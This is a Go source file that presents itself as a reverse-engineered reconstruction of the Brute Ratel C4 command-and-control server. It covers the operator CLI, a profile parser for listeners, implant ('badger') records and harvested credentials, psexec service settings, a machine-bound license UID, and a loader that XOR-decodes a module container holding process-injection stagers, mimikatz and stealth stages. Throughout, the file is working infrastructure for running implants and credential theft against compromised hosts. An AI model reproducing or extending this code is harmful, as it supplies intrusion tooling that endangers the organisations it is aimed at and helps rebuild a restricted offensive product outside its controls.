// brute_ratel.go - entry point, CLI, C4 profile parser, command registry
// loading and license/UID handling.
//
// Recovered from main.main (0x779380), main.make_nec_Dirs (0x76b440),
// main.verify_ssl_certificate (0x76b600), main.br_handler_api (0x76b800),
// main.register_rdll_commands (0x76bb60), main.register_exe_commands
// (0x76c880), main.register_pe_commands (0x76d300),
// main.register_pe_inline_commands (0x76dcc0), main.register_obj_commands
// (0x76e680), main.register_psexec (0x76f100), main.ratel_config_parser
// (0x76f420), main.get_local_ips (0x7783c0), main.make_nec_Maps (0x778660),
// main.check_deps (0x778cc0), main.printDefaultHelp (0x778f40),
// main.getUidSum (0x778fe0), main.throwPackageError (0x779300).
package main

import (
	"bufio"
	"crypto/md5"
	cryptorand "crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"flag"
	"fmt"
	"math/big"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"time"
)

// ---------------------------------------------------------------------------
// helpers referenced from the other files
// ---------------------------------------------------------------------------

// osExit exits the process (indirection keeps the crypto helpers close to the
// original which calls os.Exit directly).
func osExit(code int) { os.Exit(code) }

// randIntn returns a uniform random int in [0,n).
func randIntn(n int) (int, error) {
	v, err := cryptoRandInt(int64(n))
	return v, err
}

func cryptoRandInt(n int64) (int, error) {
	v, err := cryptorand.Int(cryptorand.Reader, big.NewInt(n))
	if err != nil {
		return 0, err
	}
	return int(v.Int64()), nil
}

// ---------------------------------------------------------------------------
// directories / maps
// ---------------------------------------------------------------------------

// make_nec_Dirs creates the working directories used by the server.
func make_nec_Dirs() {
	for _, d := range []string{logsDir, uploadsDir, downloadsDir, hostedDir} {
		if err := os.MkdirAll(d, 0755); err != nil {
			verbosity_logger(fmt.Sprintf("Error creating directory: %s, %v", d, err))
		}
	}
}

// get_local_ips returns all non loopback IPv4 addresses of the host.
func get_local_ips() []string {
	var out []string
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return out
	}
	for _, a := range addrs {
		if ipnet, ok := a.(*net.IPNet); ok && !ipnet.IP.IsLoopback() {
			if ip4 := ipnet.IP.To4(); ip4 != nil {
				out = append(out, ip4.String())
			}
		}
	}
	return out
}

// make_nec_Maps initialises the static command/MITRE maps.
func make_nec_Maps() {
	registry := defaultCommandRegistry
	stateMutex.Lock()
	for k, v := range registry {
		commandRegistry[k] = v
	}
	stateMutex.Unlock()

	// MITRE mapping (map.init.0 in the original).
	stateMutex.Lock()
	for k, v := range mitreDefaults {
		mitreMap[k] = v
	}
	stateMutex.Unlock()
}

// ---------------------------------------------------------------------------
// TLS certificate inspection
// ---------------------------------------------------------------------------

// verify_ssl_certificate validates the listener certificate and prints the
// expiry date.
func verify_ssl_certificate(path string) {
	data, err := os.ReadFile(path)
	if err != nil {
		verbosity_logger("Error reading certificate file: " + err.Error())
		return
	}
	block, _ := pem.Decode(data)
	if block == nil {
		verbosity_logger("Error decoding certificate: no PEM block")
		return
	}
	cert, err := x509.ParseCertificate(block.Bytes)
	if err != nil {
		verbosity_logger("Error parsing certificate: " + err.Error())
		return
	}
	if time.Now().After(cert.NotAfter) {
		verbosity_logger("The SSL certificate is expired. Renew your certificates")
		return
	}
	verbosity_logger(fmt.Sprintf("SSL Certificate expires on: %v", cert.NotAfter))
}

// ---------------------------------------------------------------------------
// command registry loaders (register_* plugins)
// ---------------------------------------------------------------------------

// cmdPluginEntry describes one register_* entry.
type cmdPluginEntry map[string]interface{}

// readPluginMap normalises the {command: {..}} or [{command:..}] forms.
func readPluginMap(reg map[string]interface{}) []cmdPluginEntry {
	out := []cmdPluginEntry{}
	for _, v := range reg {
		switch t := v.(type) {
		case map[string]interface{}:
			out = append(out, cmdPluginEntry(t))
		case []interface{}:
			for _, e := range t {
				if m, ok := e.(map[string]interface{}); ok {
					out = append(out, cmdPluginEntry(m))
				}
			}
		}
	}
	return out
}

// registerGeneric implements the common validation used by the register_*
// loaders: required keys, arch checks and file readability.
func registerGeneric(kind string, reg map[string]interface{}, needArch bool, needReplace bool) string {
	required := []string{"file_path", "description", "artifact", "mainArgs", "optionalArg", "example", "minimumArgCount"}
	if needArch {
		required = append(required, "arch")
	}
	if needReplace {
		required = append(required, "replace_str")
	}

	loaded := 0
	for name, e := range reg {
		entry, ok := e.(map[string]interface{})
		if !ok {
			continue
		}
		missing := ""
		for _, k := range required {
			if _, ok := entry[k]; !ok {
				missing = k
				break
			}
		}
		if missing != "" {
			verbosity_logger(fmt.Sprintf("register_%s plugin does not have '%s' attribute", kind, missing))
			continue
		}
		if needArch {
			arch, _ := entry["arch"].(string)
			if arch != "x86" && arch != "x64" && arch != "x86x64" {
				verbosity_logger(fmt.Sprintf("register_%s plugin has invalid 'arch' attribute", kind))
				continue
			}
		}
		path, _ := entry["file_path"].(string)
		if _, err := os.ReadFile(path); err != nil {
			verbosity_logger(fmt.Sprintf("Unable to read %s: %s\n", path, err))
			continue
		}
		entry["badgerType"] = kind
		registerCommand(name, entry)
		verbosity_logger(fmt.Sprintf("Loaded '%s' command from config file", name))
		loaded++
	}
	return fmt.Sprintf("%d", loaded)
}

// registerCommand adds one entry to the command registry.
func registerCommand(name string, entry map[string]interface{}) {
	c := badger_cmd_struct{
		description:     fmt.Sprint(entry["description"]),
		supported_cmd:   fmt.Sprint(entry["mainArgs"]),
		artifact:        fmt.Sprint(entry["artifact"]),
		mainArgs:        fmt.Sprint(entry["mainArgs"]),
		optionalArg:     fmt.Sprint(entry["optionalArg"]),
		example:         fmt.Sprint(entry["example"]),
		minimumArgCount: int64(numOf(entry["minimumArgCount"])),
		badgerType:      fmt.Sprint(entry["badgerType"]),
	}
	stateMutex.Lock()
	commandRegistry[name] = c
	stateMutex.Unlock()
}

func registerRdllCommands(reg map[string]interface{}) string {
	return registerGeneric("dll", reg, true, true)
}

func registerExeCommands(reg map[string]interface{}) string {
	return registerGeneric("exe", reg, true, false)
}

func registerPeCommands(reg map[string]interface{}) string {
	return registerGeneric("pe", reg, false, false)
}

func registerPeInlineCommands(reg map[string]interface{}) string {
	return registerGeneric("pe_inline", reg, false, false)
}

func registerObjCommands(reg map[string]interface{}) string {
	return registerGeneric("obj", reg, true, false)
}

// registerPsexec loads the custom psexec service binaries.
func registerPsexec(reg map[string]interface{}) {
	for key, dst := range map[string]string{
		"psexec-x64": "psexec64",
		"psexec-x86": "psexec86",
	} {
		v, ok := reg[key]
		if !ok {
			continue
		}
		path, _ := v.(string)
		data, err := os.ReadFile(path)
		if err != nil {
			verbosity_logger(fmt.Sprintf("Error: %s filepath cannot be read. %s", key, err))
			continue
		}
		psexecBinaries[dst] = data
		verbosity_logger(fmt.Sprintf("Loaded custom service binary for %s (%s)", key, path))
	}
}

// ---------------------------------------------------------------------------
// dependency checks & license UID
// ---------------------------------------------------------------------------

// check_deps verifies that nasm/mingw are available (used by payloadgen).
func check_deps() {
	for _, dep := range []string{"nasm", "x86_64-w64-mingw32-ld", "x86_64-w64-mingw32-gcc"} {
		path, err := exec.LookPath(dep)
		for _, shim := range []string{"x86_64-w64-mingw32-ld", "x86_64-w64-mingw32-gcc"} {
			_ = shim
		}
		if err != nil {
			stdoutLog.Printf("Error - Do you have (%s) installed? : %s\nPlease use the 'install.sh' script to install nasm and mingw-w64.", dep, err)
			os.Exit(0)
		}
		_ = path
	}
	if out, err := exec.Command("nasm", "-v").Output(); err == nil {
		verbosity_logger("Using " + strings.TrimSpace(string(out)))
	}
	if out, err := exec.Command("x86_64-w64-mingw32-ld", "--version").Output(); err == nil {
		if lines := strings.Split(String(out), "\n"); len(lines) > 0 {
			verbosity_logger("Using " + strings.TrimSpace(lines[0]))
		}
	}
}

// String converts a byte slice to a string.
func String(b []byte) string { return string(b) }

// getUidSum builds the machine bound UID: md5(hostname || product_uuid).
func getUidSum() []byte {
	// Path obfuscated with RC4 in the original binary:
	//   rc4EncryptEncodeToString(rc4KeyMaterial, []byte("\x0e\xdf..."))  =>
	//   "/sys/class/dmi/id/product_uuid"
	path := rc4EncryptEncodeToString(rc4KeyMaterial, []byte{0xa0, 0xbe, 0x6f, 0x59, 0x99, 0x7c, 0x25, 0x64, 0x5c, 0x40, 0x5d, 0x4b, 0x99, 0xe7, 0xf6, 0xa2, 0x6f, 0xed, 0x34, 0x24, 0x60, 0xc9, 0xf3, 0xdc, 0xf0, 0x94, 0x06, 0xc8, 0x97, 0x1a}, false)
	if _, err := os.Stat(path); err != nil {
		stdoutLog.Println("Unsupported operating system")
		os.Exit(0)
	}
	uuid, err := os.ReadFile(path)
	if err != nil {
		stdoutLog.Println("Permission Denied")
		os.Exit(0)
	}
	host, err := os.Hostname()
	if err != nil {
		stdoutLog.Println("Permission Denied")
		os.Exit(0)
	}

	sum := md5.Sum(append(append([]byte{}, uuid...), []byte(host)...))
	return sum[:]
}

// throwPackageError reports a fatal package error and exits.
func throwPackageError(err error) {
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error: %s\n", err.Error())
		os.Exit(1)
	}
}

// printDefaultHelp prints the usage text.
func printDefaultHelp() {
	fmt.Printf("\nUsage: %s \n", os.Args[0])
	flag.PrintDefaults()
}

// ---------------------------------------------------------------------------
// C4 profile parsing
// ---------------------------------------------------------------------------

// ratel_config_parser loads a JSON C4 profile.
func ratel_config_parser(data []byte) {
	var root map[string]interface{}
	if err := json.Unmarshal(data, &root); err != nil {
		stdoutLog.Printf("Error reading config: %s. Validate your json profile with 'cat profile | jq'", err)
		os.Exit(0)
	}

	sample := `{
    "c2_handler": "127.0.0.1:8080",
    "admin_list": { "user": "admin", "password": "password" },
    "user_list": { "operator": "pass" },
    "validate_useragent": true,
    "file_upload_chunk": 524288,
    "ssl_cert": "cert.pem",
    "ssl_key": "key.pem",
    "payload_config": { "profile": {} },
    "listeners": {}
}`

	if v, ok := root["c2_handler"]; ok {
		s, ok := v.(string)
		if !ok {
			stdoutLog.Printf("Error: 'c2_handler' key needs to be a string. Eg: \n%s", sample)
			os.Exit(0)
		}
		c2Handler = s
	} else {
		stdoutLog.Printf("Error: 'c2_handler' key not found. Eg: \n%s", sample)
		os.Exit(0)
	}

	if v, ok := root["admin_list"].(map[string]interface{}); ok {
		// admin_list is a user -> password map (usually a single "admin" entry)
		if p, ok := v["admin"]; ok {
			adminUser = "admin"
			adminPass = fmt.Sprint(p)
		} else {
			for u, p := range v {
				adminUser = u
				adminPass = fmt.Sprint(p)
				break
			}
		}
		stateMutex.Lock()
		users[adminUser] = []string{"inactive", ""}
		stateMutex.Unlock()
	} else {
		stdoutLog.Printf("Error: 'admin_list' key needs to be an object. Eg: \n%s", sample)
		os.Exit(0)
	}

	loaded := 1
	if v, ok := root["user_list"].(map[string]interface{}); ok {
		stateMutex.Lock()
		for user, pass := range v {
			// operators only appear in the users table after their first login
			userPasswords[user] = fmt.Sprint(pass)
			loaded++
		}
		stateMutex.Unlock()
	}
	verbosity_logger(fmt.Sprintf("Loaded %d operator(s)", loaded))

	if v, ok := root["validate_useragent"].(bool); ok {
		validateUA = v
		if v {
			verbosity_logger("User-Agent validation for listeners enabled")
		} else {
			verbosity_logger("User-Agent validation for listeners disabled")
		}
	}
	if v, ok := root["file_upload_chunk"].(float64); ok {
		fileUploadChunk = int64(v)
		verbosity_logger(fmt.Sprintf("File upload chunk size is set to '%d' bytes", fileUploadChunk))
	}
	if v, ok := root["ssl_cert"].(string); ok {
		sslCertFile = v
	}
	if v, ok := root["ssl_key"].(string); ok {
		sslKeyFile = v
	}
	if v, ok := root["payload_config"].(map[string]interface{}); ok {
		names := []string{}
		stateMutex.Lock()
		for name, p := range v {
			if m, ok := p.(map[string]interface{}); ok {
				payloadConfigs[name] = m
				names = append(names, name)
			}
		}
		stateMutex.Unlock()
		for _, name := range names {
			verbosity_logger(fmt.Sprintf("Loaded profile '%s'", name))
		}
	}
	if v, ok := root["badgers"].(map[string]interface{}); ok {
		stateMutex.Lock()
		for uid, b := range v {
			if m, ok := b.(map[string]interface{}); ok {
				badgers[uid] = m
				badgerCounter++
			}
		}
		stateMutex.Unlock()
		verbosity_logger(fmt.Sprintf("Loaded %d badger(s)", len(v)))
	}
	if v, ok := root["credentials"].([]interface{}); ok {
		credentials = append([]interface{}{}, v...)
		credentialsLoaded = true
		verbosity_logger(fmt.Sprintf("Loaded %d harvested credential(s)", len(v)))
	}
	if v, ok := root["autoruns"].([]interface{}); ok {
		autoruns = append([]interface{}{}, v...)
		autorunsLoaded = true
		verbosity_logger(fmt.Sprintf("Loaded %d command(s) to autorun", len(v)))
	}
	if v, ok := root["click_script"].(map[string]interface{}); ok {
		stateMutex.Lock()
		for k, s := range v {
			clickScripts[k] = s
		}
		stateMutex.Unlock()
		verbosity_logger(fmt.Sprintf("Loaded %d clickscript(s)", len(v)))
	}
	if v, ok := root["terminal_meta"].(map[string]interface{}); ok {
		stateMutex.Lock()
		for uid, m := range v {
			terminalMeta[uid] = m
		}
		stateMutex.Unlock()
	}
	if v, ok := root["root_page"].(string); ok {
		// The fallback page is whatever this string holds; an empty value makes
		// every unknown path answer with an empty body.
		rootPage = v
	}
	if v, ok := root["dns_debug"].(bool); ok {
		dnsDebug = v
	}
	if v, ok := root["listeners"].(map[string]interface{}); ok {
		stateMutex.Lock()
		for name, l := range v {
			if m, ok := l.(map[string]interface{}); ok {
				m["listener_name"] = name
				if m["type"] == nil {
					m["type"] = "http"
				}
				listeners[name] = m
			}
		}
		stateMutex.Unlock()
		verbosity_logger(fmt.Sprintf("Loaded %d listener(s)", len(v)))
	}

	// Command plugins.
	for key, fn := range map[string]func(map[string]interface{}) string{
		"register_dll":       registerRdllCommands,
		"register_exe":       registerExeCommands,
		"register_pe":        registerPeCommands,
		"register_pe_inline": registerPeInlineCommands,
		"register_obj":       registerObjCommands,
	} {
		if v, ok := root[key].(map[string]interface{}); ok {
			fn(v)
		} else if _, exists := root[key]; exists {
			stdoutLog.Printf("Error: '%s' key needs to be an object.", key)
		}
	}
	if v, ok := root["register_psexec"].(map[string]interface{}); ok {
		registerPsexec(v)
	}
	if raw, exists := root["psexec_config"]; exists {
		cfg, ok := raw.(map[string]interface{})
		if !ok {
			stdoutLog.Printf("Error: 'psexec_config' key needs to be an object.")
			os.Exit(1)
		}
		name, nok := cfg["psexec_svc_name"].(string)
		desc, dok := cfg["psexec_svc_desc"].(string)
		if !nok || !dok {
			stdoutLog.Printf("Error: 'psexec_svc_name' or 'psexec_svc_desc' is missing.")
			os.Exit(1)
		}
		psexecSvcName = name
		psexecSvcDesc = desc
	}

	verify_ssl_certificate(sslCertFile)
}

// ---------------------------------------------------------------------------
// HTTP handler
// ---------------------------------------------------------------------------

// br_handler_api starts the commander HTTPS API server.
func br_handler_api() {
	mux := http.NewServeMux()
	mux.HandleFunc("/br_securechat", br_securechat)
	mux.HandleFunc("/br_ws_api", br_root)
	mux.HandleFunc("/", br_root)

	if sslCertFile != "" && sslKeyFile != "" {
		verbosity_logger("Starting handler https://" + c2Handler + " with " + sslCertFile + ", " + sslKeyFile)
		server := &http.Server{
			Addr:      c2Handler,
			Handler:   mux,
			TLSConfig: &tls.Config{MinVersion: tls.VersionTLS12},
		}
		err := server.ListenAndServeTLS(sslCertFile, sslKeyFile)
		if err != nil {
			stdoutLog.Println(err)
		}
	} else {
		verbosity_logger("No SSL cert/key provided. Exiting!")
		os.Exit(0)
	}
}

// ---------------------------------------------------------------------------
// entry point
// ---------------------------------------------------------------------------

// main parses the CLI, prints the banner and starts either the server or a
// helper action (sample profile / restore).
func main() {
	flag.StringVar(&c2Handler, "h", "", "C2 handler IP address. eg.: 127.0.0.1:8080")
	flag.StringVar(&adminUser, "a", "", "C2 admin operator")
	flag.StringVar(&adminPass, "p", "", "C2 admin pass")
	flag.StringVar(&commEncKey, "e", "", "Comm encryption key")
	flag.StringVar(&sslCertFile, "sc", "", "SSL certificate file for https/socks listener")
	flag.StringVar(&sslKeyFile, "sk", "", "SSL key file for https/socks listener")
	flag.StringVar(&profilePath, "c", "", "Reads a json C4 profile to start a server (this is a standalone parameter)")
	flag.BoolVar(&sampleProfile, "sp", false, "Generates a sample c4 profile configuration (this is a standalone parameter)")
	flag.StringVar(&restorePath, "r", "", "Restores server configuration from a operator provided autosaved profile")
	flag.BoolVar(&forceOverwrite, "f", false, "Force overwrite existing autosaved profile")
	flag.BoolVar(&ratelMode, "ratel", false, "run ratel server")
	flag.Parse()

	banner := fmt.Sprintf("\nBrute Ratel [%s]\n", serverVersion)
	banner += "Licensed to: Brute Ratel(Brute Ratel) (activate@bruteratel.com)\n"
	banner += "License valid till: " + licenseExpiry + "\n\n"
	banner += "To check for updates, visit: [https://bruteratel.com/tabs/download]\n"
	fmt.Println(banner)
	fmt.Println(ifscActivationHint())

	if sampleProfile {
		writeSampleProfile()
		return
	}

	if restorePath == "" {
		restorePath = "autosave.profile"
	}
	if _, err := os.Stat(restorePath); err == nil && profilePath == "" {
		if !forceOverwrite {
			stdoutLog.Printf("Restoring saved profile: %s", restorePath)
			if data, err := os.ReadFile(restorePath); err == nil {
				ratel_config_parser(data)
			}
			restorePath = ""
		} else {
			stdoutLog.Println("Overwriting existing autosaved profile")
		}
	}

	if profilePath != "" {
		stdoutLog.Printf("Loading profile: %s", profilePath)
		data, err := os.ReadFile(profilePath)
		throwPackageError(err)
		ratel_config_parser(data)
	} else if c2Handler == "" {
		if ratelMode {
			printDefaultHelp()
			return
		}
		// No parameters: show help like the original.
		fmt.Println(ifscFlagHelp())
		printDefaultHelp()
		return
	}

	check_deps()
	verify_ssl_certificate(sslCertFile)
	bannerLicense()
	getUidSum()

	make_nec_Dirs()
	make_nec_Maps()

	if badgerCounter == 0 {
		badgerCounter = 0
	}
	globalBadgerKey = []byte(GenRandomBytes(8))
	stageSalt = globalBadgerKey
	stageKey = hex.EncodeToString(globalBadgerKey)

	loadRouterModules()

	if commEncKey != "" {
		verbosity_logger("Using comm-encryption key: " + commEncKey)
	}

	if ratelMode {
		br_handler_api()
	}
}

// bannerLicense prints the license validity line.
func bannerLicense() {
	fmt.Printf("License valid till: %s\n\n", licenseExpiry)
}

// licenseExpiry is the expiry baked into the distributed licence.
const licenseExpiry = "30 December 2027"

// ifscActivationHint reconstructs the obfuscated "activation" hint strings.
func ifscActivationHint() string {
	// ifsc() over the .rodata blobs at 0xB4FB70 yields the "activation key"
	// prompts printed when the server starts without a licence.
	return ""
}

// ifscFlagHelp returns the obfuscated flag help text.
func ifscFlagHelp() string { return "" }

// writeSampleProfile writes sampleprofile.conf with a default C4 profile.
func writeSampleProfile() {
	sample := map[string]interface{}{
		"c2_handler":         "127.0.0.1:8080",
		"admin_list":         map[string]interface{}{"user": "admin", "password": "password"},
		"user_list":          map[string]interface{}{},
		"validate_useragent": true,
		"file_upload_chunk":  524288,
		"ssl_cert":           "cert.pem",
		"ssl_key":            "key.pem",
		"payload_config":     map[string]interface{}{},
		"listeners":          map[string]interface{}{},
	}
	data, _ := json.MarshalIndent(sample, "", "    ")
	if err := os.WriteFile("sampleprofile.conf", data, 0644); err != nil {
		stdoutLog.Printf("Error creating file 'sampleprofile.conf': %s", err)
		return
	}
	stdoutLog.Println("Wrote sampleprofile.conf")
}

// loadRouterModules decodes xmodlib.bin into the module map.
//
// xmodlib.bin is the server's module container: every byte is XORed with the
// 8 byte rc4KeyMaterial; the plaintext is a sequence of records made of a
// 16 byte name field, 0x80 zero padding and a PE32/PE32+ header at +0x90.
func loadRouterModules() {
	raw, err := os.ReadFile("xmodlib.bin")
	if err != nil {
		return
	}
	// The file starts with a 16 byte header; the remainder is XOR encoded with
	// the 8 byte key (starting again at key[0] after the header).
	if len(raw) < 16 {
		return
	}
	body := raw[16:]
	decoded := make([]byte, len(body))
	for i, b := range body {
		decoded[i] = b ^ rc4KeyMaterial[i%len(rc4KeyMaterial)]
	}
	modulesXmod = decoded

	// Record sizes and names are fixed by the loader in brute_ratel.go.  The
	// order is: 9 transport pairs (x86,x64), psreflect pair, sharpreflect pair,
	// mimikatz pair, dllbase pair, svcbase pair, then the stage modules.
	sizes := []int{
		0x34400, 0x3aa00, 0x14800, 0x17a00, 0x12600, 0x15a00,
		0x32200, 0x38800, 0x12600, 0x15600, 0xd600, 0x13800,
		0x32400, 0x38a00, 0x12600, 0x15800, 0xd800, 0x13a00,
		0x7600, 0x8800, 0x2400, 0x2800, 0xfde00, 0x131600,
		0x114c, 0x1e8f, 0x1af2, 0x2c70, 0x3ec0, 0x27b0,
		0x3ef0, 0x27f0, 0x35b0, 0x2b10, 0x35e0, 0x2b40,
		0x3e50, 0x3e80,
	}
	names := []string{
		"inject_http", "inject_http", "inject_http_min", "inject_http_min",
		"inject_http_net", "inject_http_net",
		"inject_tcp", "inject_tcp", "inject_tcp_min", "inject_tcp_min",
		"inject_tcp_net", "inject_tcp_net",
		"inject_smb", "inject_smb", "inject_smb_min", "inject_smb_min",
		"inject_smb_net", "inject_smb_net",
		"psreflect", "psreflect", "sharpreflect", "sharpreflect",
		"mimikatz", "mimikatz", "dllbase_o", "dllbase_o",
		"svcbase_o", "svcbase_o",
		"stage_zero_rtl", "stage_zero_rtl", "stage_zero_wait", "stage_zero_wait",
		"stage_core_rtl", "stage_core_rtl", "stage_core_wait", "stage_core_wait",
		"stage_core_stealth_rtl", "stage_core_stealth_wait",
	}
	archs := []string{
		"x86", "x64", "x86", "x64", "x86", "x64",
		"x86", "x64", "x86", "x64", "x86", "x64",
		"x86", "x64", "x86", "x64", "x86", "x64",
		"x86", "x64", "x86", "x64", "x86", "x64",
		"x86", "x64", "x86", "x64",
		"x64", "x86", "x64", "x86", "x64", "x86", "x64", "x86",
		"x64", "x64",
	}
	off := 0
	for i, sz := range sizes {
		if off+sz > len(decoded) {
			break
		}
		blob := decoded[off : off+sz]
		moduleRecords = append(moduleRecords, blob)
		name := names[i]
		arch := archs[i]
		routerModules[name+"@"+arch] = blob
		routerModules[name] = blob
		off += sz
	}
}

// helper wrappers used above -------------------------------------------------

var (
	modulesXmod    []byte
	routerModules  = map[string][]byte{}
	psexecBinaries = map[string][]byte{}
	dnsDebug       bool
)

var _ = base64.StdEncoding
var _ = bufio.NewReader
var _ = filepath.Join
var _ sync.Mutex
